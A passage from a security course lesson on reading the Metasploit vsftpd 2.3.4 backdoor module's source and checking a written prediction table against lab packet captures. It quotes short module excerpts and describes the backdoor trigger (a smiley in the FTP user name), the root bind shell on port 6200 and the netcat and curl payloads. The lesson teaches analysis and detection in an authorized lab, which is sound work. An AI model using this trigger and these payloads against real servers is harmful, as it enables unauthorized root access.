P2 HOLDS: before PASS RR, after PASS A
P3 HOLDS: plain users tT
P4 HOLDS: USER fv5q:) then PASS MupmA in stream 3
P5 HOLDS: 6200 attempt 0.0033 s after PASS; server reply none
P6 HOLDS: first 3 bytes, hex 69640a
P7 HOLDS: next 105 bytes, last byte 0a, stream 4
P8 HOLDS: PASS x1 USER x2
```

Expected: all eight rows hold again. Which numbers changed because the run had no separate check, and which because the payload was different? Why is there no server reply after the password this time, and is that a failure of P5?

**Part 2: When port 6200 is already open**

Purpose: use the source to predict a run you didn't make.

Do: run the block. It prints the two places where the module handles finding port 6200 already open. Then write the rows you would add to the prediction table for a check and a run against a target whose backdoor is still listening from an earlier run.

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/src
# Print each place the module handles port 6200 already being open, with two lines before and five after
grep -n -B2 -A5 'already open' vsftpd_234_backdoor.rb
```

```text
88-    nsock = self.connect(false, { 'RPORT' => 6200 }) rescue nil
89-    if nsock
90:      print_error("The port used by the backdoor bind listener is already open/in-use (6200/TCP)")
91:      return Exploit::CheckCode::Unknown('Backdoor bind listener port 6200 is already open')
92-    end
93-
94-    vprint_status("Connecting to FTP service")
95-    connect
96-
--
136-    if nsock
137-      # Chance are, we will fail, but doesn't hurt to try
138:      print_warning("The port used by the backdoor bind listener is already open. Trying...")
139-      begin
140-        handle_backdoor(nsock)
141-      rescue
142-        vprint_error("Someone has beat us to it, the backdoor is already in-use!")
143-        raise Msf::Exploit::Failed, "Backdoor already in-use"
```

Expected: rows for the check (what the first knock gets, what the check answers, whether an FTP connection follows) and rows for the run (what it prints, what it sends on port 6200, and when it gives up). Compare yours with the course's under Check your answers.

**Part 3: Where the rest lives**

Purpose: plan the reading a full review needs.

Do: for the three things this lesson found that the module's source can't tell you (the root shell listening on port 6200, the process and the named pipe the payload makes on the target, and the seven seconds before the session line), write one line each: which file or fact would answer it, and what you would look for there.

Expected: three lines, each naming a place to read and a question to answer there.

## Summary

- A module's source is a short text file that holds every connection it opens, every byte it sends and every message it prints.
- Read the version you ran: a URL pinned to the release tag, proved by a hash, and the license that lets you quote it.
- Search for the few names that touch the network (`connect`, `put`, `get_once`, `rand_text_alphanumeric`), then read each hit in place.
- Write a prediction table, with the source lines for each row, before you look at any evidence.
- Test each row with a program that prints its evidence: all eight rows held on [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7)'s capture and on [Detecting and removing Meterpreter](22-09_detecting-and-removing-meterpreter.md) (Lesson 22.9)'s.
- The exploit module predicts the traffic; what is left on the target comes from the backdoor, the payload and how the target runs its services, and those need reading too.

### Key terms

- **Pinned version:** A copy of source code tied to one named release, so what you read is what ran.
- **Prediction table:** A list, written before looking at the evidence, of what a tool should leave in a capture or log, each row with the source lines it comes from.
- **Verbose message:** A message a module prints only when its `VERBOSE` setting is on; in Metasploit, the `vprint_` methods.

## Check your answers

1. **The newest version may not be the code that ran.** The tag names the release on the course's Kali, 6.4.135, so the file is the one that ran on December 5, and its hash lets anyone check that.
2. **The notes say nothing; the code says exactly what is sent.** Unknown side effects is an admission, not a description. The methods show every connection, send and wait.
3. **`check`, run by the AutoCheck file the module prepends.** The line `prepend Msf::Exploit::Remote::AutoCheck` adds code that prints that message and calls `check` at the start of `run`.
4. **Line 175 sends `PASS` and no `get_once` follows it; the comment two lines below says so.** The capture should show the next attempt at port 6200 before any reply to the password, as P5 found: 0.0018 seconds against 26.8007.
5. **A text search matches the word wherever it is.** Of the nine lines, one sets the default port and three are a comment, a printed message and an error text that contain the word; read each hit before you count it.
6. **It is fitted to what you saw.** A prediction can only be wrong if it is written first; one written afterward will agree with the evidence whatever the source says.
7. **That port 6200 was already open: the backdoor was triggered before the capture.** The source's own branch for that case prints an error in `check` and returns Unknown, so the run would look different from P1 onward.
8. **Its fixed text, `Session `, also begins a console line that this module's source doesn't contain.** Make the test search for longer fixed text, or for the whole message pattern with its value, and look at each match.
9. **Any two of: the shell listening on port 6200, which is the backdoor's code in the altered vsftpd; that it runs as root, which comes from the FTP service being started as root; the `nc` process and the named pipe in `/tmp`, which come from the payload module's text.**

**Try it answers.**

1. The real run printed eight `HOLDS`. **The opening order is `6200 21 6200 21 6200` and `RR` before the password, one knock and one FTP connection fewer, because there was no separate check; there are two `USER` lines instead of three for the same reason. P7's size is 105 bytes instead of 94 because the payload was the `curl` fetch command, not `nc`. There is no reply after the password because none had been sent when the capture ended ([Detecting and removing Meterpreter](22-09_detecting-and-removing-meterpreter.md) (Lesson 22.9)'s cut keeps every FTP packet); P5 still holds, since the attempt at port 6200 came 0.0033 seconds after the password.**
2. The real run printed lines 88 to 96 and 136 to 143. **Check: the first knock on port 6200 is accepted (SYN and ACK), the module prints that the port used by the backdoor bind listener is already open and returns Unknown, and no FTP connection follows. Run: with the default AutoCheck on, the check answers Unknown and the AutoCheck file stops the run before `exploit` (with it off, the run prints the warning on line 138, sends `id` on the open connection, and fails with "Backdoor already in-use" if the answer has no `uid=`). Either way, no `USER` with a smiley is sent.**
3. **For example: "Port 6200 and root: read the backdoor's code in the altered vsftpd 2.3.4 source, and how the target starts its FTP service ([Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7) found it started as root)." "Payload leftovers: read the payload module `cmd/unix/reverse_netcat` and its command text, which names the pipe in `/tmp`." "Seven seconds: read the handler and session code the module calls in `handler(s)`, and look for a wait or a test before the session is announced."**

## Sources and further reading

Sources and facts checked as of December 6, 2026. Every source file below was read in full from the framework's public repository at the release tag, not from a summary.

- Rapid7, Metasploit Framework release 6.4.135: [`modules/exploits/unix/ftp/vsftpd_234_backdoor.rb`](https://github.com/rapid7/metasploit-framework/blob/6.4.135/modules/exploits/unix/ftp/vsftpd_234_backdoor.rb), SHA-256 `b1e32c513fe544b9398687b89919a6052f5cb2417768327e16c47245faad9e40`; [`LICENSE`](https://github.com/rapid7/metasploit-framework/blob/6.4.135/LICENSE) and [`COPYING`](https://github.com/rapid7/metasploit-framework/blob/6.4.135/COPYING); [`lib/msf/core/exploit/remote/tcp.rb`](https://github.com/rapid7/metasploit-framework/blob/6.4.135/lib/msf/core/exploit/remote/tcp.rb) for `connect`; [`lib/msf/core/exploit/remote/auto_check.rb`](https://github.com/rapid7/metasploit-framework/blob/6.4.135/lib/msf/core/exploit/remote/auto_check.rb) for the automatic check; [`lib/msf/core/module/ui/message/verbose.rb`](https://github.com/rapid7/metasploit-framework/blob/6.4.135/lib/msf/core/module/ui/message/verbose.rb) for `vprint_`; [`Gemfile.lock`](https://github.com/rapid7/metasploit-framework/blob/6.4.135/Gemfile.lock) for the library versions.
- Rapid7, rex-core 0.1.36: [`lib/rex/io/stream.rb`](https://github.com/rapid7/rex-core/blob/v0.1.36/lib/rex/io/stream.rb) for `get_once`. Rapid7, rex-text 0.2.63: [`lib/rex/text/rand.rb`](https://github.com/rapid7/rex-text/blob/v0.2.63/lib/rex/text/rand.rb) for `rand_text_alphanumeric`.
- Ruby 3.3 documentation (read December 21, 2026): [Kernel#rand](https://docs.ruby-lang.org/en/3.3/Kernel.html) for the range of `rand(6)`; [Literals](https://docs.ruby-lang.org/en/3.3/syntax/literals_rdoc.html) for `#{...}` in double quotes and none in single quotes; [Control Expressions](https://docs.ruby-lang.org/en/3.3/syntax/control_expressions_rdoc.html) for `unless`; [Comments](https://docs.ruby-lang.org/en/3.3/syntax/comments_rdoc.html) and [Methods](https://docs.ruby-lang.org/en/3.3/syntax/methods_rdoc.html).
- [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7), [Detecting and removing Meterpreter](22-09_detecting-and-removing-meterpreter.md) (Lesson 22.9) and [Running an authorized test end to end](22-11_running-an-authorized-test-end-to-end.md) (Lesson 22.11) of this course: the two captures and their hashes, the console lines, the target's `ps` and `netstat` output, and the timeline.
- WSL2 Ubuntu 24.04, read on December 6, 2026: the manual pages of `curl` (`-f`, `-s`, `-S`, `-o`), `sha256sum`, `sed` (`-n`), `grep` (`-c`, `-e`, `-n`, `-E`, `-o`, `-A`, `-B`), `wc` (`-l`), `column` (`-t`, `-s`), `awk` (`match`, `RSTART`, `RLENGTH`, `substr`, `sub`, `index`) and `tshark` (`-r`, `-Y`, `-T fields`, `-e`, `-q`, `-z follow`).

The module's lines printed in this lesson are from the Metasploit Framework and are redistributed under its license, whose notice, conditions and disclaimer follow as the framework's `COPYING` file gives them:

```text
Copyright (C) 2006-2026, Rapid7, Inc.
All rights reserved.

Redistribution and use in source and binary forms, with or without modification,
are permitted provided that the following conditions are met:

    * Redistributions of source code must retain the above copyright notice,
    this list of conditions and the following disclaimer.

    * Redistributions in binary form must reproduce the above copyright notice,
    this list of conditions and the following disclaimer in the documentation
    and/or other materials provided with the distribution.

    * Neither the name of Rapid7, Inc. nor the names of its contributors
    may be used to endorse or promote products derived from this software
    without specific prior written permission.

THIS SOFTWARE IS PROVIDED BY THE COPYRIGHT HOLDERS AND CONTRIBUTORS "AS IS" AND
ANY EXPRESS OR IMPLIED WARRANTIES, INCLUDING, BUT NOT LIMITED TO, THE IMPLIED
WARRANTIES OF MERCHANTABILITY AND FITNESS FOR A PARTICULAR PURPOSE ARE
DISCLAIMED. IN NO EVENT SHALL THE COPYRIGHT OWNER OR CONTRIBUTORS BE LIABLE FOR
ANY DIRECT, INDIRECT, INCIDENTAL, SPECIAL, EXEMPLARY, OR CONSEQUENTIAL DAMAGES
(INCLUDING, BUT NOT LIMITED TO, PROCUREMENT OF SUBSTITUTE GOODS OR SERVICES;
LOSS OF USE, DATA, OR PROFITS; OR BUSINESS INTERRUPTION) HOWEVER CAUSED AND ON
ANY THEORY OF LIABILITY, WHETHER IN CONTRACT, STRICT LIABILITY, OR TORT
(INCLUDING NEGLIGENCE OR OTHERWISE) ARISING IN ANY WAY OUT OF THE USE OF THIS
SOFTWARE, EVEN IF ADVISED OF THE POSSIBILITY OF SUCH DAMAGE.
```

---

Previous: [Running an authorized test end to end](22-11_running-an-authorized-test-end-to-end.md) (Lesson 22.11)

[Module 22 overview](00_Module_overview.md)

Next: [Password strength on your own hashes](22-13_password-strength-on-your-own-hashes.md) (Lesson 22.13)
